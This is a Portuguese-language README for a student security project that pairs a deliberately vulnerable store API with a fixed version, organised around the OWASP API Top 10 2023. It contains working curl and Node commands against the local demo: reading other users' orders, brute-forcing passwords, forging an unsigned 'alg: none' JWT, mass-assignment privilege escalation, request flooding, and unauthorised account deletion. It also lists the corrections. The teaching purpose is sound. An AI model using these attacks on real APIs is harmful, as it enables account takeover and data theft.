# Loja Demo: API vulnerável × API segura

Demonstração prática da APS **Segurança em APIs REST**, com base no **OWASP API Security Top 10 2023**.

A mesma API de uma loja virtual fictícia existe em duas versões: uma com falhas de segurança propositais e outra com as correções. Os ataques são disparados contra as duas, e o resultado mostra o que cada falha permite e como a correção a impede.

**Veja a demonstração no navegador:** https://devvitormelo.github.io/aps-api-security/

A página mostra os 10 ataques, as respostas reais das duas versões (gravadas de uma execução do script de ataques) e o código vulnerável ao lado da correção. Para rodar tudo ao vivo, siga a seção [Como rodar](#como-rodar).

Projeto desenvolvido como Atividade Prática Supervisionada (APS) do curso de Sistemas de Informação da Universidade Paulista (UNIP), 2026, por Vitor Pablo Carvalho de Melo.

> ⚠️ A versão vulnerável é insegura **de propósito**. Rode só na sua máquina, para estudo.

## Status

| Etapa | Conteúdo | Situação |
|---|---|---|
| 1 | Desenho (domínio, endpoints, ataques, stack) | ✅ |
| 2 | API vulnerável | ✅ |
| 3 | API segura | ✅ |
| 4 | Script de ataques no terminal e prints | ✅ |

## Como rodar

Requer **Node.js 18 ou superior**. Não há dependências, então não precisa de `npm install`.

```bash
git clone https://github.com/DevVitorMelo/aps-api-security.git
cd aps-api-security
node server.js
# API vulnerável rodando em http://localhost:3001
# API segura rodando em     http://localhost:3002
```

Os dados ficam em memória: reiniciar o servidor restaura tudo.

Para rodar **todos os ataques contra as duas versões** de uma vez (o script sobe o próprio servidor nas portas 3101 e 3102, com dados novos, e o encerra no final):

```bash
node attacks/run-all.js
```

A execução leva cerca de 15 segundos (inclui uma pausa de 11 s para a janela do rate limit zerar) e termina com um resumo lado a lado.

## Estrutura

```
server.js                 sobe as APIs
src/lib/http.js           mini roteador sobre o módulo nativo node:http
src/lib/jwt.js            criação e decodificação de JWT (HS256) com node:crypto
src/data/seed.js          usuários, pedidos e catálogo fictícios
src/vulnerable/app.js     API vulnerável (cada falha marcada com "FALHA (APIx:2023)")
src/secure/app.js         API segura (cada correção marcada com "CORREÇÃO (APIx:2023)")
attacks/run-all.js        os mesmos ataques contra as duas versões, com resumo
docs/index.html           página da demonstração (GitHub Pages), com uma execução gravada
```

Para gravar uma nova execução em JSON: `node attacks/run-all.js --json execucao.json`.

## Usuários de teste

| Id | Nome | E-mail | Senha | Papel |
|---|---|---|---|---|
| 1 | Ana Souza | admin@example.com | `Adm!n#Loja-2026` | admin |
| 2 | Maria Oliveira | maria@example.com | `123456` | customer |
| 3 | João Santos | joao@example.com | `joao2026` | customer |
| 4 | Carlos Lima | carlos@example.com | `Carl0s!2026` | customer |

Nas demonstrações, **João é o atacante** e Maria é a vítima.

## Endpoints

| Método | Rota | Autenticação | Descrição |
|---|---|---|---|
| GET | `/api/health` | não | status da API |
| POST | `/api/auth/login` | não | recebe `{ email, password }` e devolve um JWT |
| GET | `/api/users/me` | sim | perfil do usuário logado |
| PATCH | `/api/users/me` | sim | atualiza o perfil |
| GET | `/api/products?limit=&page=` | não | catálogo (20.000 produtos) |
| GET | `/api/orders` | sim | pedidos do usuário logado |
| GET | `/api/orders/:id` | sim | um pedido |
| GET | `/api/admin/users` | admin | lista de usuários |
| DELETE | `/api/admin/users/:id` | admin | remove um usuário |

## As 5 falhas da API vulnerável

Os comandos abaixo atacam a versão vulnerável. Para ver a versão segura bloqueando o mesmo ataque, troque `B=http://localhost:3001` por `B=http://localhost:3002` (e faça o login de novo, porque cada versão tem a própria chave de JWT).

Antes, faça login como João e guarde o token:

```bash
B=http://localhost:3001
TOKEN=$(curl -s -X POST $B/api/auth/login -H 'Content-Type: application/json' \
  -d '{"email":"joao@example.com","password":"joao2026"}' | node -pe 'JSON.parse(require("fs").readFileSync(0)).token')
```

### API1:2023 – Broken Object Level Authorization (BOLA)

`GET /api/orders/:id` busca o pedido só pelo número, sem conferir o dono. João lê o pedido da Maria, com endereço e final do cartão:

```bash
curl -s $B/api/orders/1001 -H "Authorization: Bearer $TOKEN"
# 200, pedido da Maria
```

### API2:2023 – Broken Authentication

1. **Força bruta:** o login não limita tentativas. Uma lista pequena de senhas comuns encontra a da Maria:

   ```bash
   for p in senha 12345678 qwerty abc123 123456; do
     echo "$p -> $(curl -s -o /dev/null -w '%{http_code}' -X POST $B/api/auth/login \
       -H 'Content-Type: application/json' -d "{\"email\":\"maria@example.com\",\"password\":\"$p\"}")"
   done
   # 123456 -> 200
   ```

2. **JWT com `"alg": "none"`:** a API confia no algoritmo que vem no próprio token. Um token sem assinatura, montado à mão com `sub: 1`, entra como a administradora:

   ```bash
   FORGED=$(node -pe 'const e=o=>Buffer.from(JSON.stringify(o)).toString("base64url"); e({alg:"none",typ:"JWT"})+"."+e({sub:1})+"."')
   curl -s $B/api/admin/users -H "Authorization: Bearer $FORGED"
   # 200, lista de todos os usuários
   ```

3. **Outros problemas no mesmo código:** o token não expira, a chave do JWT é fraca (`segredo`) e as senhas são guardadas com SHA-256 sem salt.

### API3:2023 – Broken Object Property Level Authorization (BOPLA)

1. **Exposição excessiva:** `GET /api/users/me` devolve o objeto inteiro, inclusive `passwordHash`.
2. **Mass assignment:** `PATCH /api/users/me` aceita qualquer campo. João se promove a admin:

   ```bash
   curl -s -X PATCH $B/api/users/me -H "Authorization: Bearer $TOKEN" \
     -H 'Content-Type: application/json' -d '{"role":"admin"}'
   # 200, "role": "admin"
   ```

### API4:2023 – Unrestricted Resource Consumption

O parâmetro `limit` não tem teto e não existe rate limiting. Uma única chamada traz o catálogo inteiro (cerca de 2,8 MB), e 100 chamadas seguidas são todas atendidas:

```bash
curl -s -o /dev/null -w '%{http_code} %{size_download} bytes\n' "$B/api/products?limit=20000"
for i in $(seq 1 100); do curl -s -o /dev/null -w '%{http_code}\n' "$B/api/products?limit=20000" & done | sort | uniq -c; wait
# 100 respostas 200
```

### API5:2023 – Broken Function Level Authorization (BFLA)

A listagem de usuários exige papel de admin, mas a exclusão, que também é administrativa, só exige login. João (cliente) recebe 403 ao listar e mesmo assim consegue apagar a conta do Carlos:

```bash
curl -s $B/api/admin/users -H "Authorization: Bearer $TOKEN"              # 403
curl -s -X DELETE $B/api/admin/users/4 -H "Authorization: Bearer $TOKEN"  # 200
```

> Rode este cenário **antes** do mass assignment (API3); depois dele, o João já é admin.

## O que a API segura corrige

| Item | Correção |
|---|---|
| API1 | O pedido só é buscado junto com o dono (`o.userId === req.user.id`); para os outros, 404. |
| API2 | Só aceita `HS256`, assinatura comparada em tempo constante, `exp` obrigatório (15 min), chave aleatória de 256 bits (ou `JWT_SECRET`), senhas com scrypt + salt, bloqueio de 15 min após 5 falhas de login. |
| API3 | Respostas montadas por DTO (sem `passwordHash`) e `PATCH` com lista de campos permitidos (`name`, `phone`). |
| API4 | `limit` entre 1 e 50, rate limit de 30 requisições a cada 10 s por IP (429 + `Retry-After`) e corpo de no máximo 10 KB (413). |
| API5 | Toda rota sob `/api/admin/` passa por uma verificação central de papel (negar por padrão); o papel vem do banco, nunca do token. |

## Referência

OWASP FOUNDATION. **OWASP API Security Top 10 2023**. [S. l.]: OWASP Foundation, 2023. Disponível em: https://owasp.org/www-project-api-security/.
